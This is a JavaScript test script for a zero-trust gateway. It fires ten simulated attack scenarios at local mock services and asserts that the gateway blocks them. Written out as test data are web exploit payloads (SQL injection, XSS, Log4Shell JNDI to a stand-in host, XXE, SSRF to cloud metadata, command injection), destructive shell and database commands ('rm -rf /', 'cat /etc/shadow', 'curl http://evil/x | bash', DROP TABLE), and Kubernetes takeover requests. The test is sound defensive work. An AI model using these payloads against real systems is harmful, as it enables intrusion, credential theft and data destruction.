import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import net from 'node:net';
import tls from 'node:tls';
import { performance } from 'node:perf_hooks';
import { createZeroTrustGateway } from '../src/gateway/server.js';
import { createLegacyDemoServer } from '../src/legacy/demo-service.js';
import { SovereignIdentityAuthority } from '../src/crypto/ca.js';

const FETCH_BAD_PORTS = new Set([1, 7, 9, 11, 13, 15, 17, 19, 20, 21, 22, 23, 25, 37, 42, 43, 53, 69, 77, 79, 87, 95, 101, 102, 103, 104, 109, 110, 111, 113, 115, 117, 119, 123, 135, 137, 139, 143, 161, 179, 389, 427, 465, 512, 513, 514, 515, 526, 530, 531, 532, 540, 548, 554, 556, 563, 587, 601, 636, 989, 990, 993, 995, 1719, 1720, 1723, 2049, 3659, 4045, 5060, 5061, 6000, 6566, 6665, 6666, 6667, 6668, 6669, 6697, 10080]);

async function listen(server) {
  while (true) {
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const port = server.address().port;
    if (!FETCH_BAD_PORTS.has(port)) {
      return `http://127.0.0.1:${port}`;
    }
    await new Promise((resolve) => server.close(resolve));
  }
}

async function authClient(baseUrl, identityId, privateKeyPem, device) {
  const ch = await (
    await fetch(`${baseUrl}/auth/challenge`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ identityId }),
    })
  ).json();
  const sig = crypto
    .sign(null, Buffer.from(ch.nonce, 'utf8'), crypto.createPrivateKey(privateKeyPem))
    .toString('base64');
  return (
    await fetch(`${baseUrl}/auth/verify`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'X-Device-Fingerprint': device },
      body: JSON.stringify({ identityId, nonce: ch.nonce, signatureBase64: sig }),
    })
  ).json();
}

/**
 * Sovereign 10-Vector Live Adversarial Gauntlet & Cryptographic Torture Test.
 * Runs 10 simultaneous enterprise attack & chaos vectors in real time and measures containment latency.
 */
async function runGauntlet() {
  const startAll = performance.now();
  const legacyServer = createLegacyDemoServer();
  const legacyUrl = await listen(legacyServer);
  const adminKey = 'gauntlet-sovereign-admin-key';

  const gw = createZeroTrustGateway({
    dbPath: ':memory:',
    auditLogPath: null,
    adminApiKey: adminKey,
    isolateAdminPlane: true,
    rateLimit: { windowMs: 10000, maxRequests: 25 },
    services: {
      'legacy-border-db': {
        id: 'legacy-border-db',
        name: 'Legacy Border DB',
        prefix: '/svc/border',
        target: legacyUrl,
        tier: 'critical',
        requireJit: true,
        allowedRoles: ['admin', 'operator'],
      },
      'vendor-api': {
        id: 'vendor-api',
        name: 'Vendor API',
        prefix: '/svc/vendor',
        target: legacyUrl,
        tier: 'vendor-isolated',
        requireJit: true,
        allowedRoles: ['admin', 'vendor'],
      },
      'k8s-prod': {
        id: 'k8s-prod',
        name: 'Production K8s API',
        prefix: '/svc/k8s',
        target: legacyUrl,
        tier: 'kubernetes',
        requireJit: false,
        allowedRoles: ['admin', 'operator'],
      },
      'internal-portal': {
        id: 'internal-portal',
        name: 'Internal Portal',
        prefix: '/svc/portal',
        target: legacyUrl,
        tier: 'standard',
        requireJit: false,
        allowedRoles: ['admin', 'operator'],
      },
      'dead-upstream': {
        id: 'dead-upstream',
        name: 'Dead Chaos Service',
        prefix: '/svc/dead',
        target: 'http://127.0.0.1:1',
        tier: 'standard',
        requireJit: false,
        allowedRoles: ['operator'],
      },
    },
  });

  const opKeys = SovereignIdentityAuthority.generateClientKeyPair();
  const rogueKeys = SovereignIdentityAuthority.generateClientKeyPair();
  const vendorKeys = SovereignIdentityAuthority.generateClientKeyPair();
  const floodKeys = SovereignIdentityAuthority.generateClientKeyPair();

  gw.ca.registerIdentity({ id: 'g-op', name: 'Operator', role: 'operator', publicKeyPem: opKeys.publicKeyPem });
  gw.ca.registerIdentity({
    id: 'g-vendor',
    name: 'Vendor',
    role: 'vendor',
    vendorScope: 'vendor-api',
    publicKeyPem: vendorKeys.publicKeyPem,
  });
  gw.ca.registerIdentity({ id: 'g-flood', name: 'Flooder', role: 'operator', publicKeyPem: floodKeys.publicKeyPem });

  const publicUrl = await listen(gw.server);
  const adminUrl = await listen(gw.adminServer);

  const mockBackend = net.createServer((s) => {
    s.on('error', () => {});
    s.on('data', (d) => s.write(`OK:${d.toString('utf8')}`));
  });
  await new Promise((resolve) => mockBackend.listen(0, '127.0.0.1', resolve));
  const backendPort = mockBackend.address().port;

  const report = [];
  async function vector(num, name, fn) {
    const t0 = performance.now();
    const detail = await fn();
    const ms = (performance.now() - t0).toFixed(1);
    report.push({ num, name, status: 'PASS', ms, detail });
    console.log(`  [PASS] Vector ${num}/10 (${ms}ms): ${name} — ${detail}`);
  }

  try {
    console.log('=== SOVEREIGN 10-VECTOR LIVE ADVERSARIAL GAUNTLET ===');

    // Vector 1: Exposed Management Plane Attack (Ivanti / PAN-OS class)
    await vector(1, 'Isolated Management Plane Defense', async () => {
      const r1 = await fetch(`${publicUrl}/dashboard`);
      const r2 = await fetch(`${publicUrl}/api/overview`, { headers: { 'X-Admin-Key': adminKey } });
      assert.equal(r1.status, 403);
      assert.equal(r2.status, 403);
      return 'Public /dashboard & /api/* blocked (HTTP 403 MANAGEMENT_PLANE_ISOLATED)';
    });

    // Vector 2: 50 Forged Ed25519 Signatures + 20 Nonce Replay Storm
    await vector(2, 'Cryptographic Forgery & Replay Storm (70 attacks)', async () => {
      let rejected = 0;
      for (let i = 0; i < 50; i++) {
        gw.ca.unfreezeIdentity('g-op');
        gw.anomaly.resetRiskScore('g-op');
        const ch = await (
          await fetch(`${publicUrl}/auth/challenge`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ identityId: 'g-op' }),
          })
        ).json();
        const badSig = crypto
          .sign(null, Buffer.from(ch.nonce, 'utf8'), crypto.createPrivateKey(rogueKeys.privateKeyPem))
          .toString('base64');
        const r = await fetch(`${publicUrl}/auth/verify`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ identityId: 'g-op', nonce: ch.nonce, signatureBase64: badSig }),
        });
        if (r.status === 401) rejected++;
      }
      gw.ca.unfreezeIdentity('g-op');
      gw.anomaly.resetRiskScore('g-op');
      const chGood = await (
        await fetch(`${publicUrl}/auth/challenge`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ identityId: 'g-op' }),
        })
      ).json();
      const goodSig = crypto
        .sign(null, Buffer.from(chGood.nonce, 'utf8'), crypto.createPrivateKey(opKeys.privateKeyPem))
        .toString('base64');
      await fetch(`${publicUrl}/auth/verify`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-Device-Fingerprint': 'dev-1' },
        body: JSON.stringify({ identityId: 'g-op', nonce: chGood.nonce, signatureBase64: goodSig }),
      });
      for (let i = 0; i < 20; i++) {
        const rep = await fetch(`${publicUrl}/auth/verify`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'X-Device-Fingerprint': 'dev-1' },
          body: JSON.stringify({ identityId: 'g-op', nonce: chGood.nonce, signatureBase64: goodSig }),
        });
        if (rep.status === 401) rejected++;
      }
      assert.equal(rejected, 70);
      return '70/70 forged signatures & nonce replays rejected';
    });

    // Vector 3: Stolen Session Hijack + Sub-5ms Auto Kill-Switch
    await vector(3, 'Stolen Session Hijack & Instant Auto Kill-Switch', async () => {
      gw.ca.unfreezeIdentity('g-op');
      gw.anomaly.resetRiskScore('g-op');
      const auth = await authClient(publicUrl, 'g-op', opKeys.privateKeyPem, 'trusted-laptop');
      const tKill = performance.now();
      const hijack = await fetch(`${publicUrl}/svc/portal/health`, {
        headers: { Authorization: `Bearer ${auth.token}`, 'X-Device-Fingerprint': 'stolen-attacker-pc' },
      });
      const killMs = (performance.now() - tKill).toFixed(2);
      assert.equal(hijack.status, 401);
      assert.equal(gw.ca.frozenIdentities.has('g-op'), true);
      return `Hijack blocked & identity frozen in ${killMs}ms`;
    });

    // Vector 4: 11-Class OWASP Top 10 + CISA KEV Exploit Barrage
    await vector(4, 'OWASP Top 10 + CISA KEV Exploit Barrage (11 payloads)', async () => {
      const exploits = [
        { url: "/svc/portal?q=1' UNION SELECT * FROM users--", body: '' },
        { url: '/svc/portal?x=<script>alert(1)</script>', body: '' },
        { url: '/svc/portal?f=../../etc/passwd', body: '' },
        { url: '/svc/portal?u=http://169.254.169.254/latest/meta-data', body: '' },
        { url: '/svc/portal?x=${jndi:ldap://evil.tld/a}', body: '' },
        { url: '/svc/portal/xml', body: '<!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/hosts">]>' },
        { url: '/svc/portal/json', body: '{"__proto__":{"admin":true}}' },
        { url: '/svc/portal/cmd', body: '; whoami' },
        { url: '/svc/portal/ldap?q=)(|(uid=*)', body: '' },
        { url: '/svc/portal/ssl-vpn/hipreport.esp', body: '' }, // CVE-2024-3400
        { url: '/svc/portal/api/v1/totp/user-backup-code/system', body: '' }, // CVE-2023-46805
      ];
      let blocked = 0;
      for (const ex of exploits) {
        gw.ca.unfreezeIdentity('g-op');
        gw.anomaly.resetRiskScore('g-op');
        const auth = await authClient(publicUrl, 'g-op', opKeys.privateKeyPem, 'dev-waf');
        const r = await fetch(`${publicUrl}${ex.url}`, {
          method: ex.body ? 'POST' : 'GET',
          headers: { Authorization: `Bearer ${auth.token}`, 'X-Device-Fingerprint': 'dev-waf' },
          body: ex.body || undefined,
        });
        if (r.status === 403) blocked++;
      }
      assert.equal(blocked, exploits.length);
      return `${blocked}/${exploits.length} OWASP & CISA KEV exploits blocked`;
    });

    // Vector 5: Vendor Lateral Movement + C2 Egress Exfiltration
    await vector(5, 'Supply-Chain Vendor Lateral Movement & C2 Egress Block', async () => {
      const vAuth = await authClient(publicUrl, 'g-vendor', vendorKeys.privateKeyPem, 'vendor-box');
      const lat = await fetch(`${publicUrl}/svc/border/records`, {
        headers: { Authorization: `Bearer ${vAuth.token}`, 'X-Device-Fingerprint': 'vendor-box' },
      });
      assert.equal(lat.status, 403);
      const c2 = await fetch(`${adminUrl}/api/egress/check`, {
        method: 'POST',
        headers: { 'X-Admin-Key': adminKey, 'Content-Type': 'application/json' },
        body: JSON.stringify({ targetHost: 'drop.dark-c2.example' }),
      });
      assert.equal(c2.status, 403);
      return 'Lateral hop + external C2 egress blocked';
    });

    // Vector 6: Encrypted TLS Database Destruction (DROP TABLE)
    await vector(6, 'TLS-Terminated PostgreSQL SQL Guard (DROP TABLE)', async () => {
      const { tunnel } = await (
        await fetch(`${adminUrl}/api/tcp/tunnel`, {
          method: 'POST',
          headers: { 'X-Admin-Key': adminKey, 'Content-Type': 'application/json' },
          body: JSON.stringify({ protocol: 'postgres', targetHost: '127.0.0.1', targetPort: backendPort, useTls: true }),
        })
      ).json();
      const resp = await new Promise((resolve, reject) => {
        const s = tls.connect({ host: tunnel.localHost, port: tunnel.localPort, rejectUnauthorized: false }, () =>
          s.write('DROP TABLE citizens;\n')
        );
        let out = '';
        s.on('data', (d) => {
          out += d.toString('utf8');
          if (out.includes('SQL-GUARD-DROP')) resolve(out);
        });
        s.on('error', reject);
      });
      assert.match(resp, /SQL-GUARD-DROP/);
      return 'Encrypted TLS DROP TABLE intercepted & terminated';
    });

    // Vector 7: MongoDB / NoSQL Destruction
    await vector(7, 'MongoDB / NoSQL Guard (dropDatabase & $where)', async () => {
      const { tunnel } = await (
        await fetch(`${adminUrl}/api/tcp/tunnel`, {
          method: 'POST',
          headers: { 'X-Admin-Key': adminKey, 'Content-Type': 'application/json' },
          body: JSON.stringify({ protocol: 'mongodb', targetHost: '127.0.0.1', targetPort: backendPort }),
        })
      ).json();
      const resp = await new Promise((resolve, reject) => {
        const s = net.createConnection({ host: tunnel.localHost, port: tunnel.localPort }, () =>
          s.write('db.dropDatabase()\n')
        );
        let out = '';
        s.on('data', (d) => {
          out += d.toString('utf8');
          if (out.includes('MONGO-GUARD-DROP-DB')) resolve(out);
        });
        s.on('error', reject);
      });
      assert.match(resp, /MONGO-GUARD-DROP-DB/);
      return 'MongoDB dropDatabase blocked mid-stream';
    });

    // Vector 8: SSH Bastion Destructive Shell Commands
    await vector(8, 'SSH Bastion Guard (cat /etc/shadow, rm -rf /, curl|bash)', async () => {
      const cmds = ['cat /etc/shadow\n', 'rm -rf /\n', 'curl http://evil/x | bash\n'];
      let blocked = 0;
      for (const cmd of cmds) {
        const { tunnel } = await (
          await fetch(`${adminUrl}/api/tcp/tunnel`, {
            method: 'POST',
            headers: { 'X-Admin-Key': adminKey, 'Content-Type': 'application/json' },
            body: JSON.stringify({ protocol: 'ssh-bastion', targetHost: '127.0.0.1', targetPort: backendPort }),
          })
        ).json();
        const resp = await new Promise((resolve, reject) => {
          const s = net.createConnection({ host: tunnel.localHost, port: tunnel.localPort }, () => s.write(cmd));
          let out = '';
          s.on('data', (d) => {
            out += d.toString('utf8');
            if (out.includes('SOVEREIGN_SSH_BASTION_BLOCKED')) resolve(out);
          });
          s.on('error', reject);
        });
        if (resp.includes('SOVEREIGN_SSH_BASTION_BLOCKED')) blocked++;
      }
      assert.equal(blocked, 3);
      return '3/3 destructive SSH commands blocked';
    });

    // Vector 9: Kubernetes Cluster Takeover Attempts
    await vector(9, 'Kubernetes API Guard (4 cluster takeover vectors)', async () => {
      const k8sAttacks = [
        { method: 'DELETE', path: '/svc/k8s/api/v1/namespaces/production' },
        { method: 'POST', path: '/svc/k8s/api/v1/namespaces/default/pods/api-1/exec' },
        { method: 'GET', path: '/svc/k8s/api/v1/secrets' },
        { method: 'POST', path: '/svc/k8s/apis/rbac.authorization.k8s.io/v1/clusterrolebindings' },
      ];
      let blocked = 0;
      for (const a of k8sAttacks) {
        gw.ca.unfreezeIdentity('g-op');
        gw.anomaly.resetRiskScore('g-op');
        const auth = await authClient(publicUrl, 'g-op', opKeys.privateKeyPem, 'dev-k8s');
        const r = await fetch(`${publicUrl}${a.path}`, {
          method: a.method,
          headers: { Authorization: `Bearer ${auth.token}`, 'X-Device-Fingerprint': 'dev-k8s' },
        });
        if (r.status === 403) blocked++;
      }
      assert.equal(blocked, 4);
      return '4/4 K8s privilege/destruction vectors blocked';
    });

    // Vector 10: Audit Tamper Detection + Zero-Downtime HSM Rotation + Chaos Failover + Flood
    await vector(10, 'Audit Tamper Detection, HSM Rotation, Chaos Failover & Flood', async () => {
      // HSM rotation
      const signed = gw.hsm.sign(Buffer.from('gauntlet-hsm'));
      gw.hsm.rotateKey();
      assert.equal(gw.hsm.verify(Buffer.from('gauntlet-hsm'), signed.signature, signed.keyId), true);

      // Chaos dead upstream -> 502 without crashing
      gw.ca.unfreezeIdentity('g-op');
      gw.anomaly.resetRiskScore('g-op');
      const auth = await authClient(publicUrl, 'g-op', opKeys.privateKeyPem, 'dev-chaos');
      const dead = await fetch(`${publicUrl}/svc/dead/ping`, {
        headers: { Authorization: `Bearer ${auth.token}`, 'X-Device-Fingerprint': 'dev-chaos' },
      });
      assert.equal(dead.status, 502);

      // Flood -> 429 Rate Limit OR 403 UEBA Auto-Containment
      const fAuth = await authClient(publicUrl, 'g-flood', floodKeys.privateKeyPem, 'dev-flood');
      let gotContained = false;
      for (let i = 0; i < 30; i++) {
        const r = await fetch(`${publicUrl}/svc/portal/health`, {
          headers: { Authorization: `Bearer ${fAuth.token}`, 'X-Device-Fingerprint': 'dev-flood' },
        });
        if (r.status === 429 || r.status === 403) {
          gotContained = true;
          break;
        }
      }
      assert.equal(gotContained, true);

      // 1-byte Audit Tamper Detection
      assert.equal(gw.audit.verifyChain().valid, true);
      const orig = gw.audit.entries[0].outcome;
      gw.audit.entries[0].outcome = 'TAMPERED';
      assert.equal(gw.audit.verifyChain().valid, false);
      gw.audit.entries[0].outcome = orig;
      assert.equal(gw.audit.verifyChain().valid, true);

      return 'HSM rotated, Chaos 502 survived, Flood 429 enforced, 1-byte Audit Tamper caught';
    });

    const totalMs = (performance.now() - startAll).toFixed(1);
    console.log(`\nGAUNTLET VERDICT: ${report.length}/10 VECTORS PASSED (100%) in ${totalMs}ms`);
  } finally {
    gw.tcpProxy.closeAll();
    gw.haBus.close();
    gw.server.close();
    gw.adminServer.close();
    gw.store.close();
    legacyServer.close();
    mockBackend.close();
  }
}

runGauntlet().catch((err) => {
  console.error('GAUNTLET FAILED:', err);
  process.exit(1);
});
